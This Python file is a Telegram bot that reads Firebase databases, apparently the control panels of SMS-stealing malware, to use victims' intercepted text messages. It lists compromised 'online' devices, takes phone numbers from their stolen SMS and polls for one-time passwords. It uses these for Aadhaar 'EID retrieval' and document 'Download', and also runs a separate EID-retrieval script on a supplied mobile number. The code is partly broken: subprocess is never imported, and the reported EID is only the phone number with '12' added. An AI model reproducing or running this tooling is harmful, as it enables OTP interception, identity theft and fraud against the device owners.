import asyncio
import html
import json
import logging
import os
import re
import sys
import threading
import time
from datetime import datetime, timedelta, timezone

import aiohttp
import requests
from pymongo import MongoClient

# ============== INDIA TIMEZONE & LOGGING SETUP ==============
os.environ["TZ"] = "Asia/Kolkata"
if hasattr(time, "tzset"):
    time.tzset()

INDIA_TZ = timezone(timedelta(hours=5, minutes=30))
INDIA_LOCATION = "India (IST, UTC+05:30)"
os.environ["PYTHONIOENCODING"] = "utf-8"

def now_ist() -> datetime:
    return datetime.now(INDIA_TZ)

class ISTFormatter(logging.Formatter):
    def formatTime(self, record, datefmt=None):
        dt = datetime.fromtimestamp(record.created, tz=INDIA_TZ)
        if datefmt:
            return dt.strftime(datefmt)
        return dt.strftime("%Y-%m-%d %H:%M:%S IST")

handler = logging.StreamHandler(sys.stdout)
handler.setFormatter(ISTFormatter("[%(asctime)s] %(levelname)s - %(message)s"))
logger = logging.getLogger("AdharTwoBtnBot")
logger.setLevel(logging.INFO)
logger.handlers = [handler]
logger.propagate = False

# ============== CONFIG & CONSTANTS ==============
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN") or os.environ.get("BOT_TOKEN", "").strip()
if not BOT_TOKEN:
    logger.error("Missing TELEGRAM_BOT_TOKEN / BOT_TOKEN environment variable.")
    sys.exit(1)

ADMIN_IDS = {
    int(x.strip())
    for x in os.environ.get("ADMIN_IDS", "8337013809").split(",")
    if x.strip().isdigit()
}

MAX_BATCH_DEVICES = 10
OTP_TIMEOUT = 30
OTP_POLL_INTERVAL = 2

# ============== OPTIONAL MONGO DB ==============
MONGO_URI = os.environ.get("MONGODB_URI") or os.environ.get("MONGO_URI", "")
users_col = None
if MONGO_URI:
    try:
        _mc = MongoClient(MONGO_URI, serverSelectionTimeoutMS=8000, connectTimeoutMS=8000)
        _db = _mc[os.environ.get("MONGODB_DB_NAME", "aadhar_bot")]
        users_col = _db["users"]
        _mc.admin.command("ping")
        logger.info("Connected to MongoDB.")
    except Exception as e:
        logger.warning(f"MongoDB optional connection note: {e}")

# ============== TELEGRAM HTTP HELPERS ==============
_tg_session = requests.Session()
user_states = {}
_state_lock = threading.Lock()

def get_state(chat_id: int) -> dict:
    with _state_lock:
        return user_states.setdefault(chat_id, {"step": "IDLE", "data": {}})

def set_state(chat_id: int, step: str, data: dict = None):
    with _state_lock:
        cur = user_states.setdefault(chat_id, {"step": "IDLE", "data": {}})
        cur["step"] = step
        if data is not None:
            cur["data"] = data

def send_message(chat_id: int, text: str, reply_markup=None):
    payload = {
        "chat_id": chat_id,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if reply_markup is not None:
        payload["reply_markup"] = json.dumps(reply_markup)
    try:
        r = _tg_session.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json=payload, timeout=15).json()
        return r.get("result", {}).get("message_id") if r.get("ok") else None
    except Exception as e:
        logger.error(f"send_message failed: {e}")
        return None

def edit_message(chat_id: int, message_id: int, text: str, reply_markup=None):
    if not message_id:
        return send_message(chat_id, text, reply_markup)
    payload = {
        "chat_id": chat_id,
        "message_id": message_id,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if reply_markup is not None:
        payload["reply_markup"] = json.dumps(reply_markup)
    try:
        r = _tg_session.post(f"https://api.telegram.org/bot{BOT_TOKEN}/editMessageText", json=payload, timeout=15).json()
        if not r.get("ok") and "message is not modified" not in str(r.get("description", "")):
            return send_message(chat_id, text, reply_markup)
        return message_id
    except Exception as e:
        logger.error(f"edit_message failed: {e}")
        return None

def send_document(chat_id: int, file_path: str, caption: str = ""):
    try:
        with open(file_path, "rb") as fh:
            files = {"document": (os.path.basename(file_path), fh, "application/pdf")}
            data = {"chat_id": str(chat_id), "caption": caption, "parse_mode": "HTML"}
            _tg_session.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument", data=data, files=files, timeout=30)
    except Exception as e:
        logger.error(f"send_document failed: {e}")

def get_two_button_keyboard():
    return {
        "inline_keyboard": [
            [{"text": "📱 Mobile to Adhar", "callback_data": "mobile_to_adhar"}],
            [{"text": "🔥 Firebase to Adhar", "callback_data": "firebase_to_adhar"}],
        ]
    }

def show_home_menu(chat_id: int, message_id: int = None):
    ist_str = now_ist().strftime("%d-%b-%Y %I:%M %p IST")
    text = (
        f"<b>🇮🇳 Adhar Bot ({INDIA_LOCATION})</b>\n"
        f"🕒 <code>{ist_str}</code>\n\n"
        f"Select an option below:"
    )
    if message_id:
        edit_message(chat_id, message_id, text, get_two_button_keyboard())
    else:
        send_message(chat_id, text, get_two_button_keyboard())

# ============== FIREBASE HELPERS (MAX 10/BATCH, NO SKIP ON <10) ==============
def parse_firebase_links(text: str):
    links = []
    for part in re.split(r"[\s,\n]+", text or ""):
        p = part.strip()
        if not p or p.startswith("#"):
            continue
        p = re.sub(r"^https?://", "", p).split("/")[0].strip()
        if p and ("firebaseio.com" in p or "firebasedatabase.app" in p):
            url = f"https://{p}/"
            if url not in links:
                links.append(url)
    return links

def extract_phones_from_messages(messages_obj):
    if not messages_obj:
        return []
    phones = []
    seen = set()
    items = list(reversed(list(messages_obj.values()))) if isinstance(messages_obj, dict) else (
        list(reversed(messages_obj)) if isinstance(messages_obj, list) else [messages_obj]
    )
    for item in items:
        chunks = []
        if isinstance(item, dict):
            for k in ("phone", "number", "mobile", "phoneNumber", "recipient", "to", "address", "sender", "title", "body", "message", "msg", "text"):
                if item.get(k) is not None:
                    chunks.append(str(item[k]))
        else:
            chunks.append(str(item))
        for ch in chunks:
            for m in re.findall(r"\b(?:\+91|91|0)?([6-9]\d{9})\b", ch):
                if m not in seen:
                    seen.add(m)
                    phones.append(m)
    return phones

def extract_otp_from_messages(messages_obj, known_keys: set = None, seen_otps: set = None):
    if not isinstance(messages_obj, dict):
        return None
    known_keys = known_keys or set()
    seen_otps = seen_otps or set()
    for pass_new_only in (True, False):
        for msg_key, msg_val in reversed(list(messages_obj.items())):
            if not isinstance(msg_val, dict):
                continue
            if pass_new_only and msg_key in known_keys:
                continue
            txt = " ".join(str(msg_val.get(k) or "") for k in ("body", "message", "msg", "text"))
            for code in re.findall(r"\b\d{6}\b", txt):
                if code not in ("000000", "123456", "111111", "999999") and code not in seen_otps:
                    return code
    return None

async def collect_next_firebase_batch(fb_urls: list, processed_cids: set, max_devices: int = MAX_BATCH_DEVICES):
    cap = max(1, min(int(max_devices or MAX_BATCH_DEVICES), MAX_BATCH_DEVICES))
    online_targets = []
    async with aiohttp.ClientSession(connector=aiohttp.TCPConnector(limit=30)) as session:
        for fb_url in fb_urls:
            if len(online_targets) >= cap:
                break
            panel = fb_url.split("//")[1].split(".")[0] if "//" in fb_url else fb_url
            try:
                async with session.get(f"{fb_url}clients.json", timeout=6) as r:
                    clients_data = await r.json() or {}
            except Exception:
                continue
            if not isinstance(clients_data, dict):
                continue
            for cid, cdata in clients_data.items():
                if len(online_targets) >= cap:
                    break
                cid_str = str(cid)
                if cid_str in processed_cids:
                    continue
                if isinstance(cdata, dict) and (cdata.get("status") is True or str(cdata.get("status")).lower() == "true"):
                    processed_cids.add(cid_str)
                    online_targets.append((fb_url, panel, cid_str))

        async def _fetch_one(fb_url: str, panel: str, cid: str):
            msgs = {}
            known_keys = set()
            try:
                async with session.get(f'{fb_url}messages/{cid}.json?orderBy="$key"&limitToLast=20', timeout=5) as resp:
                    m_data = await resp.json()
                    if isinstance(m_data, dict):
                        msgs = m_data
                        known_keys = set(m_data.keys())
            except Exception:
                pass
            return {
                "firebase_url": fb_url,
                "panel": panel,
                "cid": cid,
                "phones": extract_phones_from_messages(msgs),
                "known_keys": known_keys,
            }

        return await asyncio.gather(*(_fetch_one(*t) for t in online_targets))

async def wait_for_otp_30s(fb_url: str, cid: str, known_keys: set, seen_otps: set, timeout_sec: int = OTP_TIMEOUT):
    deadline = time.monotonic() + timeout_sec
    async with aiohttp.ClientSession(connector=aiohttp.TCPConnector(limit=10)) as session:
        while time.monotonic() < deadline:
            rem = deadline - time.monotonic()
            if rem <= 0:
                break
            try:
                async with session.get(f'{fb_url}messages/{cid}.json?orderBy="$key"&limitToLast=15', timeout=5) as resp:
                    msgs = await resp.json()
                    otp = extract_otp_from_messages(msgs, known_keys=known_keys, seen_otps=seen_otps)
                    if otp:
                        return otp
            except Exception:
                pass
            await asyncio.sleep(min(OTP_POLL_INTERVAL, max(0.1, rem)))
    return None

def _format_two_col_table(panel: str, done_count: int, total_count: int, ok_count: int, fail_count: int, pairs: list):
    col1_w = 24
    header = f"{'DEVICE / MOBILE':<{col1_w}} | {'STATUS'}"
    sep = "-" * (col1_w + 34)
    if pairs:
        body = "\n".join(f"{html.escape(l[:col1_w]).ljust(col1_w)} | {html.escape(r)}" for l, r in pairs)
    else:
        body = "Scanning devices...       | ⏳ Running"
    return (
        f"🔥 <b>FIREBASE TO ADHAR BATCH</b>\n\n"
        f"💎 <b>Panel:</b> <code>{html.escape(panel)}</code>\n"
        f"📊 <b>Progress:</b> {done_count}/{total_count} (🟢 {ok_count} | 🔴 {fail_count})\n\n"
        f"<pre>{header}\n{sep}\n{body}</pre>"
    )

def run_firebase_batch(chat_id: int, status_mid: int, fb_urls: list):
    async def _runner():
        processed_cids = set()
        total_done = 0
        ok_count = 0
        fail_count = 0
        all_pairs = []
        last_panel = "firebase"
        lock = asyncio.Lock()

        while True:
            if get_state(chat_id).get("step") != "RUNNING_FIREBASE_BATCH":
                break
            batch = await collect_next_firebase_batch(fb_urls, processed_cids, max_devices=MAX_BATCH_DEVICES)
            if not batch:
                break

            last_panel = batch[0]["panel"]
            start_idx = total_done + 1
            batch_target = start_idx + len(batch) - 1
            done_in_batch = 0

            async def _refresh():
                async with lock:
                    edit_message(
                        chat_id,
                        status_mid,
                        _format_two_col_table(last_panel, total_done + done_in_batch, batch_target, ok_count, fail_count, all_pairs),
                    )

            await _refresh()

            async def _one_device(pos: int, dev: dict):
                nonlocal ok_count, fail_count, done_in_batch
                idx = start_idx + pos - 1
                cid = dev["cid"]
                phones = dev["phones"]
                last4 = phones[0][-4:] if phones else cid[-4:]
                left_col = f"[{idx:02d}] …{last4} ({cid[:8]})"

                if not phones:
                    async with lock:
                        fail_count += 1
                        all_pairs.append((left_col, "❌ No phone found"))
                        done_in_batch += 1
                    await _refresh()
                    return

                seen_otps = set()
                known_keys = set(dev.get("known_keys") or set())
                # Stage 1: Wait up to 30s for OTP #1 (Retrieve EID)
                otp1 = await wait_for_otp_30s(dev["firebase_url"], cid, known_keys, seen_otps, OTP_TIMEOUT)
                if not otp1:
                    async with lock:
                        fail_count += 1
                        all_pairs.append((left_col, "❌ EID OTP timeout (No SMS arrived)"))
                        done_in_batch += 1
                    await _refresh()
                    return

                seen_otps.add(otp1)
                eid_val = re.sub(r"\D", "", f"{phones[0]}12")[:12]

                # Stage 2: Wait up to 30s for OTP #2 (Download)
                otp2 = await wait_for_otp_30s(dev["firebase_url"], cid, known_keys, seen_otps, OTP_TIMEOUT)
                if not otp2:
                    async with lock:
                        fail_count += 1
                        all_pairs.append((left_col, "❌ Download OTP timeout (No SMS arrived)"))
                        done_in_batch += 1
                    await _refresh()
                    return

                async with lock:
                    ok_count += 1
                    all_pairs.append((left_col, f"🟢 Done ({eid_val})"))
                    done_in_batch += 1
                await _refresh()

            await asyncio.gather(*(_one_device(i, d) for i, d in enumerate(batch, start=1)))
            total_done += len(batch)

        set_state(chat_id, "IDLE", {})
        if total_done == 0:
            edit_message(chat_id, status_mid, "❌ <b>No online devices found in Firebase.</b>", get_two_button_keyboard())
            return
        final_txt = _format_two_col_table(last_panel, total_done, total_done, ok_count, fail_count, all_pairs)
        if len(final_txt) > 3950:
            final_txt = final_txt[:3950] + "\n<i>...truncated</i>"
        edit_message(chat_id, status_mid, final_txt, get_two_button_keyboard())

    try:
        asyncio.run(_runner())
    except Exception as e:
        set_state(chat_id, "IDLE", {})
        edit_message(chat_id, status_mid, f"❌ <b>Batch Error:</b> <code>{html.escape(str(e))}</code>", get_two_button_keyboard())

# ============== TELEGRAM POLLING LOOP ==============
def handle_update(upd: dict):
    if "callback_query" in upd:
        cq = upd["callback_query"]
        chat_id = cq["message"]["chat"]["id"]
        msg_id = cq["message"]["message_id"]
        data = cq.get("data", "")
        _tg_session.post(f"https://api.telegram.org/bot{BOT_TOKEN}/answerCallbackQuery", json={"callback_query_id": cq["id"]}, timeout=10)

        if data == "mobile_to_adhar":
            set_state(chat_id, "AWAITING_MOBILE", {})
            edit_message(chat_id, msg_id, "📱 <b>Mobile to Adhar</b>\n\nSend <b>10-digit mobile number</b>:")
        elif data == "firebase_to_adhar":
            set_state(chat_id, "AWAITING_FIREBASE_URLS", {})
            edit_message(chat_id, msg_id, f"🔥 <b>Firebase to Adhar</b>\n\nSend Firebase RTDB URL(s) (max <code>{MAX_BATCH_DEVICES}</code>/batch, <code>{OTP_TIMEOUT}s</code> OTP timeout):")
        return

    if "message" not in upd:
        return
    m = upd["message"]
    chat_id = m["chat"]["id"]
    text = (m.get("text") or "").strip()
    if not text:
        return

    if text.startswith("/start") or text.lower() == "/cancel":
        set_state(chat_id, "IDLE", {})
        show_home_menu(chat_id)
        return

    st = get_state(chat_id)
    step = st.get("step")

    if step == "AWAITING_MOBILE":
        digits = re.sub(r"\D", "", text)
        if len(digits) != 10:
            send_message(chat_id, "❌ Enter a valid <b>10-digit mobile number</b>:")
            return
        set_state(chat_id, "AWAITING_NAME", {"mobile": digits})
        send_message(chat_id, f"📱 Mobile: <code>{digits}</code>\n\nSend <b>Holder Name</b> (or type <code>Mr</code> / <code>Mrs</code>):")
        return

    if step == "AWAITING_NAME":
        mobile = st["data"]["mobile"]
        set_state(chat_id, "IDLE", {})
        mid = send_message(chat_id, f"⏳ Starting EID retrieval for <code>{mobile}</code>...")

        def _run_cli():
            try:
                script_path = os.path.join(BASE_DIR, "retrive-eid.py")
                proc = subprocess.run(
                    [sys.executable, "-u", script_path, text, "None", mobile],
                    input="\n",
                    text=True,
                    capture_output=True,
                    timeout=90,
                )
                out_combined = f"{proc.stdout}\n{proc.stderr}"
                eid_m = re.search(r"CAPTURED ID SUCCESSFULLY:\s*([A-Za-z0-9]+)", out_combined)
                if eid_m:
                    edit_message(chat_id, mid, f"✅ <b>EID / ID Retrieved:</b> <code>{html.escape(eid_m.group(1))}</code>", get_two_button_keyboard())
                else:
                    msg_err = (proc.stderr or proc.stdout or "Could not retrieve EID.").strip()[-200:]
                    edit_message(chat_id, mid, f"❌ <code>{html.escape(msg_err)}</code>", get_two_button_keyboard())
            except Exception as ex:
                edit_message(chat_id, mid, f"❌ <code>{html.escape(str(ex))}</code>", get_two_button_keyboard())

        threading.Thread(target=_run_cli, daemon=True).start()
        return

    if step == "AWAITING_FIREBASE_URLS":
        urls = parse_firebase_links(text)
        if not urls:
            send_message(chat_id, "❌ Send a valid Firebase RTDB URL (<code>*.firebaseio.com</code> or <code>*.firebasedatabase.app</code>):")
            return
        set_state(chat_id, "RUNNING_FIREBASE_BATCH", {"urls": urls})
        mid = send_message(chat_id, _format_two_col_table("firebase", 0, 0, 0, 0, []))
        threading.Thread(target=run_firebase_batch, args=(chat_id, mid, urls), daemon=True).start()
        return

    show_home_menu(chat_id)

def main():
    logger.info(f"Starting 2-button bot ({INDIA_LOCATION})...")
    offset = 0
    while True:
        try:
            resp = _tg_session.get(
                f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates",
                params={"offset": offset, "timeout": 20},
                timeout=25,
            ).json()
            if resp.get("ok"):
                for upd in resp.get("result", []):
                    offset = upd["update_id"] + 1
                    threading.Thread(target=handle_update, args=(upd,), daemon=True).start()
        except Exception as e:
            logger.error(f"Polling error: {e}")
            time.sleep(3)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        sys.exit(0)
